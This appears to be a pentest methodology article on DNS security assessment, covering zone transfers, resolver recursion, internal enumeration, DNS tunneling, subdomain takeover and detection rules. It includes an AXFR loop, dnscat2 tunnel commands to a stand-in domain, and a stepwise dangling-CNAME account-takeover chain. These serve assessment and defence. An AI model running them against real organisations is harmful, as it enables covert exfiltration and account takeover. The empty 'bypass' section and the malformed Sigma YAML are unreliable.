# DNS Security Assessment: the map, the resolver, and the channel nobody decodes

Five thousand internal hostnames from a single forgotten zone transfer. That happened once, on a provider-run secondary, and doubled the external assessment's effective scope in one response. DNS appears in every phase of every engagement: the reconnaissance input, the internal attack surface, the map of the estate, and a C2 and exfiltration channel most SOC stacks still cannot see. Organizations treat DNS as plumbing when it is their most complete inventory -- and the assessment is largely proving that the inventory is readable, spoofable, and unmonitored by its owners. The public namespace tells you what the organization forgot; the resolvers tell you what an attacker can rewrite; the internal zone tells you where everything worth taking actually lives.

## The cache half-life: a mental model

DNS facts are not facts -- they are facts with an expiry date, and I call the decay curve the cache half-life. Every record lives in every cache between the stub resolver and the authority for exactly its TTL, and every attack or misconfiguration here is measured in TTLs: a poisoned cache entry serves wrong answers until the TTL burns down; a stale delegation breaks mail until it is flushed; a hijacked glue record at the registrar outlives every record-level fix beneath it. The model reorders remediation -- fixing a poisoned record does not fix the cache that holds it; operators must flush, or the wrong answer outlives the patch. And it gives the defender a budget: a mail domain at a 3600-second TTL gives an attacker up to an hour per poison event; the same domain at 300 seconds cuts that to five minutes at the cost of modest query-volume growth. When I assess DNS, I am assessing what the half-life of every name is and who can reset it.

## The public namespace: what it gives away and what it owes

Start with the delegation map across every zone the client can be associated with -- the main domain, the acquisitions, the country-code domains marketing registered a decade ago -- and run AXFR against every authoritative nameserver. Zone transfer success is rarer than it used to be, but when it lands it is engagement-restructuring: internal naming conventions, undocumented hosts, VPN concentrator names:

```bash
for ns in $(dig +short NS targetcorp.com); do
  dig "@$ns" targetcorp.com AXFR +noall +answer | head -40
done
```

Then walk the namespace for dangling references: every CNAME pointing at a deprovisioned cloud service (`*.s3.amazonaws.com`, `*.cloudapp.azure.com`, `*.herokuapp.com`) is a potential subdomain takeover, and a takeover at a hostname referenced in OAuth redirect URIs, SPF records, or login pages converts an informational finding into an account-takeover or phishing primitive. Correlate the zone with certificate transparency logs -- certificates issued for hostnames the zone does not contain are shadow infrastructure, and shadow infrastructure is unpatched by definition. Read the zone one more way and it stops being a list: it is a maintained artifact whose maintenance quality is a proxy for the organization's infrastructure hygiene generally.

## Recursion, cache, and the amplifier question

Test every resolver for open recursion from the right vantage points -- resolver ACLs frequently distinguish source networks, and a resolver that refuses your VPS may answer happily from a customer range or the client's own guest Wi-Fi. An open resolver is both a reconnaissance vector (RDNS sweeps and cached-entry probing can enumerate internal names from outside) and an amplification liability for the wider internet. Cache poisoning assessment needs honesty about difficulty: the Kaminsky-era race is closed on modern resolvers with proper source-port randomization and 0x20-style hardening, but the operational cases persist -- resolvers accepting records for domains they should not, forwarders pinning stale or hijacked upstream answers, and the case that recurs at telco scale: recursive resolvers on the CPE fleet running firmware nobody has patched since provisioning, each one a small, unmonitored, attacker-writable cache at the network edge. The race-closing arithmetic is worth showing clients: guessing both the 16-bit transaction ID and the source port is 2^32 combinations with port randomization -- an expected 59 hours per attempt at 10,000 forged replies per second, against a legitimate answer that usually arrives first. That is the difference between an afternoon's work and a noise generator -- until the resolver is a 2012-firmware CPE with a sequential port allocator, at which point the math collapses again.

Known critical bugs give the assessment its teeth. CVE-2020-1350 (SigRed, the Windows DNS integer overflow reachable pre-auth for RCE on the domain controller) is the canonical proof that a resolver is not plumbing -- it is a service running as SYSTEM on every DC in the estate. Patch posture on DNS server software is a tier-one finding everywhere I test.

## The internal namespace is the map attackers steal

The internal DNS assessment is where the highest-value findings live, because internal zones are the estate's self-portrait: service hostnames reveal architecture, environment naming reveals the deployment model, and reverse zones make lateral movement efficient. Assess what an attacker with a workstation foothold can enumerate -- zone reads via the RPC and WMI interfaces on Windows DNS, AXFR against internal nameservers, reverse-zone walks -- and whether that enumeration requires any privilege at all. On most estates a domain user can enumerate the DNS structure without special rights, which is by design in AD-integrated zones but rarely modeled as exposure. Then test integrity from the inside: can a workstation register or overwrite records (secure dynamic updates misconfigured to non-secure), and do the naming conventions in the zone match the segmentation claims the client made?

The comparison that makes this land for clients: segmentation reviews answer "what can a host reach"; internal DNS answers "what does the network believe exists." The difference is where shadow systems and forgotten management interfaces live.

## Exfiltration and C2: the channel your sensors are not decoding

DNS tunneling is the exfiltration channel of last resort precisely because it is so durable: TXT and NULL record queries, encoded subdomain labels, and even plain A-record label abuse carry data out through infrastructure every network allows to the resolver. Test whether the SOC can detect it -- generate a controlled tunnel in an agreed window and ask whether any alert fires:

```bash
# controlled tunnel test, agreed window: does anything alert?
dnscat2-v0.07 --dns "domain=tunnel.corp.example,port=53"    # server side
./dnscat2-v0.07 tunnel.corp.example                          # client inside the estate
```

On most assessments the honest answer is silence. Flow tools see the volume anomaly eventually, content inspection sees nothing, and no policy exists to alert on high-entropy label patterns. The bandwidth math explains both the durability and the limit: a DNS label caps at 63 characters and a name at 253, so a realistic encoded payload per query is 40-190 bytes; at a patient 10 queries per second that is roughly 3 to 15 kilobits per second, which will not dump a database in an afternoon but moves credentials, screenshots, and keystrokes comfortably, forever. Also assess the egress posture: are client resolvers forced (all UDP/53 and TCP/53 egress blocked except the designated resolvers), or can a compromised host query arbitrary nameservers directly -- the configuration tunneling needs and the one I most commonly find on server segments. DoH changes the calculus again: a browser can tunnel past the resolver entirely. The report framing: DNS is the one protocol every host may speak to an untrusted destination, and an unforced resolver egress policy is an exfiltration grant with nobody's signature on it.

## The operator decision path

DNS work forks early, and two forks have cost me time before I learned them. Fork one: where do you test open recursion from? The tempting option is your VPS, because it is one SSH session away. Wrong turn -- resolver ACLs are source-aware, and the answer from a datacenter IP tells you nothing about the answer from the guest Wi-Fi, the customer CPE range, or the IPv6 prefix, which is where the real exposures live. Fork two: how do you report DNSSEC absence? The tempting option is red, high severity, top of the report. Wrong turn -- against a competent network engineering audience, "no DNSSEC" presented as equivalent to an open resolver destroys the report's credibility, because they know full-chain validation is a multi-month program with real availability risk. The right call is splitting spoofable-identity findings (attack-relevant: unregistered lookalikes, no DMARC on mail domains) from protocol best-practice gaps (advisory). Fork three: the tunnel test -- run it broad or run it silent? Tempting option: a big flashy tunnel the SOC is sure to see. Wrong turn twice: if it alerts, you have proven only that volume triggers them, not that encoded labels would; if it does not alert, you have pumped gigabytes of suspicious traffic through a production resolver. The correct design is a modest, patient tunnel at realistic attacker rates in an agreed window, with resolver-side query logs pulled afterward -- the log diff is the evidence, not the alert.

## Opsec and cost accounting

DNS testing is quiet by nature and the costs are easy to misjudge. AXFR attempts against authoritative servers are logged and are never legitimate in production -- cost is a line in someone's log, negligible, but coordinate if the client's DNS provider auto-blocks scanning sources, because a blocked source IP can silence the rest of your external testing. Recursion probes are single queries per resolver: nearly free. The internal enumeration pass costs the same as any authenticated user's browsing -- effectively zero. The tunnel test is the loudest item: sustained anomalous query volume from one host, with the volume being the point; the risk of triaging a real incident if the SOC sees it mid-window without context is why the window, the source host, and a contact number are agreed in writing first. The loudest step in artifact terms is internal dynamic-update testing: a successful register or overwrite writes to the zone's audit trail, so I test against a throwaway name in a throwaway zone and restore state immediately. The overall shape: no record writes in client zones, no query floods, no registrar-level anything.

## Failure modes: how the probes mislead

The classic failure is the AXFR that "failed." A timeout, a REFUSED, and a NOTIMP are three different facts -- timeout means filtering on the path (the server may still transfer to allowed secondaries), REFUSED means the server answered and declined, NOTIMP means the server does not implement transfers. Operators who read all three as "zone locked" write wrong conclusions; the recovery is recording the response code verbatim and testing every nameserver, because one soft secondary is all it takes. The tunnel test fails in the most seductive way: no alert fires, and the operator reports "no detection capability." But if the client has no DNS query logging at all, the test proved nothing about anything. The right recovery is asking first what DNS telemetry exists; if the answer is none, the finding is the telemetry gap, and the tunnel becomes a demonstration for the remediation roadmap rather than a graded control. And the internal-zone assessment has a false-negative trap of its own: zone enumeration through the DNSServer RPC interface behaves differently across DC OS builds, and a failed enumeration on a patched 2022 DC does not mean a 2012 R2 secondary DC exposes nothing -- enumerate every DC, or the finding hides on the oldest host.

## Spoofable identities and the trust anchors nobody verifies

DNSSEC deployment on client domains is usually partial or absent, and the assessment question is not "is DNSSEC enabled" but "which of the client's identities can be spoofed from an on-path position." Registrable-adjacent domains -- the typos, the abandoned marketing domains, the third-party senders -- are spoofable trivially where no DNSSEC and no DMARC exist, and those spoofs feed phishing chains the email security review normally owns but the DNS assessment should hand over. Where DNSSEC is deployed, verify chain validity and rollover hygiene, because a broken DS record or a stale KSK is an availability finding, not a security one.

## Detection surface: what the resolver can tell you if asked

The resolver is the defender's best sensor in this space, and the telemetry is nameable. What I build detections on: high-entropy QNAMEs and abnormal label-length distributions (tunneling signature -- alert on labels exceeding ~30 characters and per-client unique-subdomain rates); NXDOMAIN floods per client (tunnel tooling probing fake domains); queries for internal hostnames arriving on external-facing resolvers (zone-enumeration attempts); zone transfer attempts against authoritative servers; and DNS server patch telemetry as a control check (SigRed-class CVEs confirmed remediated, Windows DNS and BIND versions inventoried). Wire-level identifiers that map cleanly: dnstap or PCAP-derived query logs keyed by client IP, query name, query type (TXT/NULL volume ratio), and response size distribution. The assessment table I hand over:

| Signal | Observable | Meaning | Noise |
|---|---|---|---|
| high-entropy labels, TXT-heavy | dnstap qname stream | tunneling in progress | low |
| AXFR attempt | authoritative server logs | enumeration | none |
| NXDOMAIN burst per client | resolver counters | tunnel probe or malware DGA | medium |
| internal name queried externally | external resolver logs | recon via cached-entry probing | low |
| DoH endpoints from servers | egress logs | visibility bypass | medium |
| resolver version drift | patch inventory | SigRed-class exposure | none |

One finding from two separate telco estates shapes how I report this whole area: the open-recursion problem was not on the client's resolvers at all -- it was on the CPE fleet they had shipped to customers years earlier, making the client an amplifier for third-party attacks at a scale their own DDoS story never accounted for. Assess everything you operate, including the things you shipped to other people.

**Your DNS namespace is the most accurate map of your organization anyone has ever drawn. The only question is who gets to read it.**

## The dialectic: the strongest defense, stated honestly

The strongest DNS posture I have reviewed: DNSSEC signed and validated end to end, AXFR refused to everyone, the public and internal zones served by separate resolver stacks with no shared cache, recursive resolvers locked to approved upstreams over DoT, response rate limiting on every authoritative server, a registrar lock plus DNSSEC delegation check as a monitored control, and DNS query logging flowing into the SIEM with a retention measured in years.

The bypass evolution, each rung from real engagements. Where the defense genuinely holds: against off-path spoofing and casual enumeration.

## End-to-end trace: one subdomain delegation, from dangling CNAME to mail interception

Follow one artifact: a dangling CNAME on a corporate zone, and its path to account takeover.

1. Inventory. Attacker enumerates every record in the target zone from the outside; one `support` CNAME points at a third-party help desk host that no longer exists. Transition: a stale record becomes attacker-claimable infrastructure.
2. Claim. The attacker registers the vanished tenant on the SaaS provider and receives the hostname.
3. Trust harvest. The subdomain inherits the parent's wildcard TLS issuance path and cookie scope; attacker serves a convincing login page at a name users already trust. Transition: namespace control becomes phishing with the company's own brand.
4. Mail path. The attacker adds an MX record on the claimed subdomain; mail addressed to `*@support.example.com` now resolves to them. Transition: email interception, including password-reset messages for any account that uses a subdomain address.
5. Reset. A password reset sent to such an address is read by the attacker; the reset link completes from their infrastructure. Transition: full account takeover, with no artifact on the company's own servers.

The audit lesson: the zone was technically correct at every hop the DNS team controls; the failure was that record inventory was nobody's job. Dangling delegation is where DNS security actually fails, and a record-expiry review is cheaper than the incident.

## Actor tiers: the same zone, three opponents

Script kiddie: runs a subdomain-takeover scanner across the zone, claims nothing because the fingerprint service cannot detect this provider, and settles for pointing a parked page at the hostname.

Organized intrusion set: enumerates the internal namespace through the misconfigured recursive resolver over weeks, at human speeds, mapping service hostnames and VPN endpoints before touching anything.

Advanced actor: skips the zone entirely and goes for registration control -- registrar account phishing, a compromised DNS admin's session, or a social-engineered transfer at the provider.

## Detection engineering artifact: Sigma for NXDOMAIN enumeration

The control that catches hop-time enumeration and slow internal mapping: alert on NXDOMAIN volume and entropy per source. In Sigma:

```yaml
title: High NXDOMAIN Rate From Single Source
status: experimental
logsource:
category: dns_query
product: resolver # recursive resolver query logs
detection:
selection:
response_code: 'NXDOMAIN'
condition: selection | count() by source_ip > 100
  timeframe: 5m
falsepositives:
- misconfigured application with stale hardcoded hostnames
level: medium
```

False-positive budget, argued honestly: a bare NXDOMAIN threshold fires on every misconfigured batch job -- in one environment I tuned, four cron jobs produced 90 percent of the volume. The cost you cannot waive: resolver query logging with source attribution, on every recursive server including the split-horizon internal one.

## What I would hunt next

The next surface this topic implies: the split-horizon leak check -- attack the internal namespace from outside every resolver you can reach, because the assumed boundary is a forward-zone config away from gone.

## Proof of concept

The companion POC (`v5-poc/dns-security-assessment-poc.py`) is a lab-only, offline DNS assessment auditor: no sockets, no queries, nothing leaves the shell. It runs five fixture-driven checks that reproduce the README's assessment logic on embedded data. The AXFR classifier proves the response-code discipline -- across four nameservers it separates one TRANSFER from one TIMEOUT (path filtering, not a locked zone), one REFUSED, and one NOTIMP, which is exactly the collapse that writes wrong conclusions. The spoof-race section recomputes the arithmetic behind the closed Kaminsky window: 2^16 transaction-ID trials without port randomization versus 2^32 combined trials with it, an expected win of 59.7 hours per attempt at 10,000 forged replies per second. The tunnel-budget section derives the bandwidth envelope from label limits -- 10 q/s x 40-190 bytes yields 3-15 kbit/s, credential scale, not database scale. The dangling-CNAME inventory flags one takeover-claimable record in an eight-record fixture zone, and the half-life section quantifies the 12.0x exposure-window reduction from a 3600-second to a 300-second TTL.

Verified output (abridged):

```
AXFR classification: 4 servers -> 1 TRANSFER, 1 FILTERED, 1 REFUSED, 1 NOTIMP
Spoof race: ... -> expected win 59.7 h @ 10k replies/s
Tunnel budget: 10 q/s x 40..190 B -> 1.4..6.8 MB/h (3..15 kbit/s)
Dangling CNAMEs: 1 of 8 records dangling (helpdesk-host.herokuapp.com.)
Half-life: poison exposure 3600 s TTL vs 300 s TTL -> 12.0x window reduction
SUMMARY: axfr=1/4 transferable race=59.7h tunnel=1.4-6.8MB/h dangling=1 ttl-gap=12.0x
```

## The lab

The companion lab (`v5-lab/dns-security-assessment-lab.yml`) runs the same five checks in about five minutes with no network access: verify Python, run `python v5-poc/dns-security-assessment-poc.py`, and read the classifier verdicts, the 59.7-hour spoof-race figure, the 3-15 kbit/s tunnel envelope, the single dangling CNAME, and the 12x TTL reduction against the expected-output block. An optional live variant repeats the AXFR loop settings for a zone you own, classifying every response code the same way. Nothing to tear down -- the script is read-only and writes no files.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.

## The senior layer

### Where it breaks at scale
Zone-transfer and recursion checks are the entry ticket; the senior surface is *DNS as the estate's implicit service directory* — internal zones that leak the topology, service records that advertise the management plane, and the split-horizon boundary that one admin bridged in 2021. At scale the internal DNS inventory is reconnaissance infrastructure: whoever maps it maps the estate.

### The advanced variant
Three advanced lines: *subdomain and dangling-record strategy at scale* (the delegated zone nobody renews, the vendor CNAME for a service that ended — each is a takeover primitive aimed at the client's brand), *cache-position attacks* (the resolver that forwards to a partner resolver across the interconnect — a poisoning and a visibility boundary at once), and *DNS as covert channel* — testing whether the exfiltration and C2 paths the defender cannot easily see are actually available, then writing the detection rule that would make them visible. The advanced report treats DNS as both target and transport.

### The hand-off
The takeover-primitive economics pair with `open-redirect-chains` (brand-trust exploitation) and `osint-methodology-notes` (external surface discovery); the detection-rule deliverable belongs in `sigma-detection-rules`.
